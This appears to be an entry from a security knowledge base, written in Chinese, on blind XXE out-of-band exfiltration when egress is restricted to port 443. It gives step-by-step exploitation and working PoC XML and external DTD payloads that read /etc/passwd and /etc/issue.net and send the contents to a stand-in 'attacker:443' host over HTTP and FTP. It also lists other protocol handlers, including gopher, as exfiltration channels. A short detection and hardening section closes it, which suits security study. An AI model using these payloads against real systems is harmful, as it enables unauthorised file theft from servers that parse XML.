---
id: web-generic-xxe-oob-egress-port-443-ftp-multiline-exfil
title: 盲 XXE 外带绕出站端口限制：仅 443 放行时把 HTTP/FTP 外带服务改挂 443，HTTP 查询串只出第一行、FTP 协议处理器按行发命令一次带全文件
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-oob-egress-port-443-ftp-multiline-exfil
tags:
- web
- xxe
- blind-xxe
- oob
- exfiltration
- ftp
- firewall-bypass
- port-443
- external-dtd
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:46:36+08:00'
  notes: 已对照原文与截图(图05/07/09-12)核对：外部 DTD 参数实体结构、SYSTEM DOCTYPE 回连确认、21/8080/8000/1337/2222 等端口被阻断而 443 通、HTTP 查询串只带出 /etc/passwd 第一行、FTP 协议处理器按行发命令挂 443 一次收全，均与原文一致；原文未附 FTP 方案截图，confidence=medium 合理；PoC 为整理后的等价示例，未复跑。
url: /docs/web/generic/xxe/web-generic-xxe-oob-egress-port-443-ftp-multiline-exfil/
draft: false
kb_aliases:
- XXE 外带 443 端口
- XXE 出站端口限制绕过
- 盲 XXE FTP 443
- XXE 外带端口白名单
- XXE HTTP 外带只能读一行
- XXE FTP 协议处理器多行外带
---

## 一句话结论

盲 XXE 做 OOB 外带时，若出口防火墙只放行 443 等少数端口（21、8080、8000、1337、2222 等被阻断），可以不改攻击链、只把接收端挪到被放行端口：HTTP 外带服务用 `http://attacker:443/x?=%payload;`，多行文件改用 `ftp://attacker:443/%payload;` 走 FTP 协议处理器（协议与端口无关，FTP 协议照样连在 443 上）——HTTP 查询串受 URL 合法字符与长度限制只能带出文件第一行，而 FTP 协议处理器会把多行内容的每一行作为独立 FTP 命令发出，一次连接即可收全整个文件。

## 原理

- **盲 XXE OOB 基本链**：外部 DTD 里 `<!ENTITY % payload SYSTEM "file:///目标文件">` 读出文件内容；`<!ENTITY % remote "<!ENTITY &#37; send SYSTEM '...%payload;...'>">` 在实体值内用 `&#37;`（`%` 的字符引用）声明参数实体 `%send`，其 SYSTEM URL 中嵌入 `%payload;`；主 XML 用 `<!DOCTYPE load SYSTEM "http://attacker/data.dtd">` 加载该 DTD 并执行 `%remote;%send;`，解析器把文件内容代入 URL 发起请求，内容出现在攻击者 HTTP/FTP 服务日志里。
- **端口过滤与协议无关**：出口防火墙通常只按 TCP 端口放行（如 443/80）。原文实测目标阻断到 21（FTP）、8080、8000、1337、2222 等端口的出站连接，而 443 通。因此不是「FTP 不能用」，而是「21 端口不通」——把自定义 FTP 服务器监听在 443、载荷写成 `ftp://attacker:443/%payload;`，Java/XML 解析器的 FTP 协议处理器仍会以 FTP 协议连 443，连接被放行。HTTP 外带服务同样可以改挂 443（原文最终 HTTP 外带 DTD 即写 `http://attacker:443/x?=%payload;`）。
- **HTTP 查询串为什么只出一行**：把文件内容塞进 HTTP URL 时，URL 必须由合法 Unicode 组成并符合 XML 库对 URL 允许字符的限制，长度通常也有限；换行等特殊字符在不同解析器里会被改写（Xerces 把换行替换成空格，System.XML 把换行做 URL 编码），且文件内容本身可能截断/破坏 URL。原文经 HTTP 外带 `/etc/passwd` 时，日志只收到第一行 `GET /x?=root:x:0:0:root:/root:/bin/bash`。
- **FTP 协议处理器为什么能带多行**：把多行文件内容嵌入 `ftp://` 的路径后，FTP 客户端把多行 URI 拆成逐行命令发送（原文：来自多行 URI 的每一行将作为单独的命令被请求）；攻击者自建 FTP 服务器记录每一条命令/路径，一次 XML 请求就能收齐所有行，无需对内容做编码或分块。
- **成立边界**：解析器须允许 DOCTYPE 外部 DTD 与参数实体；目标要能出站到攻击者放行端口；文件内容含 `%`、`&` 等会破坏实体声明/值（FTP 路径里还可能被截断）；JDK/解析器的换行处理差异见关联卡。

## 触发条件

- 目标解析用户可控 XML，无回显（盲 XXE），且允许 DOCTYPE、外部 DTD 和外部参数实体。
- 目标出站受端口白名单限制：21/高端口被阻断，443（或其它业务放行端口）可达。
- 攻击者可在 VPS 上把 HTTP/FTP 接收端监听到 443（root 权限或云安全组放行 TCP 443）。
- 待外带文件是多行文本（`/etc/passwd`、配置文件等），HTTP 查询串只能拿到第一行。

## 利用步骤

1. **确认外部实体生效**：向 XML 入口提交 `<!DOCTYPE send SYSTEM 'http://attacker/PING_ME'>`（DOCTYPE 名任意，无内部子集），观察自建 HTTP 服务是否收到来自目标服务器（日志中可见目标出口 IP）的 `GET /PING_ME`；收到即证明外部 DTD 加载可用、可出网。
2. **试 HTTP 外带并观察限制**：在攻击者 HTTP 服务放 `data.dtd`（`%payload` 读文件、`%remote` 构造 `%send` 指向 `http://attacker/x?=%payload;`），主 XML 改为 `<!DOCTYPE load SYSTEM 'http://attacker/data.dtd'>` 提交；看日志拿到内容。若只收到第一行或请求失败，即确认 URL 长度/换行限制。
3. **探测放行端口**：在 21、23、80、443、8080、8000、1337、2222 等端口起监听（或看目标连接尝试），确认哪些端口被出口防火墙放行；原文结论是 21 等被阻断、443 通。
4. **接收端改挂 443**：HTTP 外带直接用 `http://attacker:443/x?=%payload;`；单行/短文件即可读。
5. **多行文件改用 FTP 协议处理器**：外部 DTD 改成 `ftp://attacker:443/%payload;`，在 443 端口运行自定义 FTP 服务器（记录 USER/PASS 及每条命令/路径），再提交同一 XML；从 FTP 日志逐行还原整个文件。
6. 换 `%payload` 的 `file://` 路径重复读取其它文件。

## PoC

确认外部实体生效（主 XML 的 DOCTYPE 直接指向攻击者 URL）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE send SYSTEM 'http://attacker/PING_ME'>
<BizRequest>
  <AccountNumber>ACCOUNT_ID</AccountNumber>
  <DateRange>PastDay</DateRange>
  <UnfinishedBatches>false</UnfinishedBatches>
</BizRequest>
```

主 XML 加载远程 DTD（外层为任意业务 XML 请求体，本例为 `POST /cgi-bin/...?cmd=<command>` 的 XML API）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE load SYSTEM 'http://attacker:443/data.dtd'>
<BizRequest>
  <AccountNumber>ACCOUNT_ID</AccountNumber>
  <DateRange>PastDay</DateRange>
  <UnfinishedBatches>false</UnfinishedBatches>
</BizRequest>
```

攻击者 443 端口 HTTP 服务上的 `data.dtd`（HTTP 查询串外带，原文最终形态）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!ENTITY % payload SYSTEM "file:///etc/issue.net">
<!ENTITY % remote "<!ENTITY &#37; send SYSTEM 'http://attacker:443/x?=%payload;'>">
%remote;
%send;
```

多行文件改用 FTP 协议处理器（FTP 服务监听 443）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!ENTITY % payload SYSTEM "file:///etc/passwd">
<!ENTITY % remote "<!ENTITY &#37; send SYSTEM 'ftp://attacker:443/%payload;'>">
%remote;
%send;
```

说明：实体值里不能直接写 `%`，用 `&#37;`（等价 `&#x25;`）；`%remote;` 展开后再 `%send;` 才触发外带。HTTP 外带 `/etc/passwd` 时攻击者日志只出现 `GET /x?=root:x:0:0:root:/root:/bin/bash`（仅第一行）；FTP 方式下每行各自成为一条 FTP 命令，一次连接收全。

## 变体与关联

- **变体：HTTP 服务也挂 443**（`http://attacker:443/x?=%payload;`），适合单行文件（如 `/etc/issue.net`）。
- **变体：其它放行端口/协议处理器**：`http(s)`、`ftp(s)`、`netdoc`、`ssh`、`php`、`file:///`（目录列举与读文件）、`gopher://{host}:{port}/{type}{request}`（可向任意 host:port 发原始 TCP 数据）、`jar:{url}!{path}` 等都可作为外带/探测通道，选端口时按放行端口替换。
- **解析器换行差异**：Xerces 把换行替成空格，System.XML 把换行 URL 编码；换行能否进入 URL 取决于解析器/URL 库实现。
- **非回显判定提示**：应用在报错里回显非法字段原值（如 `Invalid value for: DateRange: 'BAD_INPUT_1111'`）并不代表实体展开后的值会进报错——该应用只校验收到的字符串/数字/CDATA 值而不使用实体引用值，仍要按 OOB 处理。
- **关联**：盲 XXE OOB 通用链见 [[web-generic-xxe-oob-exfil]]；Java HTTP handler 拒换行、JDK 版本边界与匿名 FTP 泄露 Java 版本见 [[web-generic-xxe-java-ftp-oob-jdk-version]]；组件入口 + FTP 外带范例见 [[web-generic-xxe-axis-servlet-soap-endpoint-ftp-oob]]。
- **边界**：所有端口出站被封、解析器禁用外部实体/外部 DTD、待读文件含 `%`/`&`（实体值非法）或 `?`/`#`（截断 FTP 路径）时，该通道失败或需换文件/编码。

## 检测与防御

- **解析器加固**：禁用 DOCTYPE（`disallow-doctype-decl=true`）或关闭外部通用/参数实体、禁止加载外部 DTD；使用默认不支持外部实体的解析器。
- **出站管控按协议而非仅端口**：只放行 443 不够——本卡即利用 443 承载 FTP 协议；应对出站做应用层代理/TLS 检查，只允许业务必需的域名与协议。
- **检测**：XML 请求体出现 `<!DOCTYPE ... SYSTEM`、`&#37;`/`&#x25;`、`ftp://`；服务器向 443 发起明文 FTP 会话（`USER anonymous`、`PASS`、`CWD/RETR` 出现在 TLS 端口上）；HTTP 请求 URL 中携带 `root:x:0:` 等文件内容特征；来自同一目标的异常外连端口扫描。
- **响应**：封禁异常出站、排查被读取的文件/配置凭据、修补 XML 解析器配置。
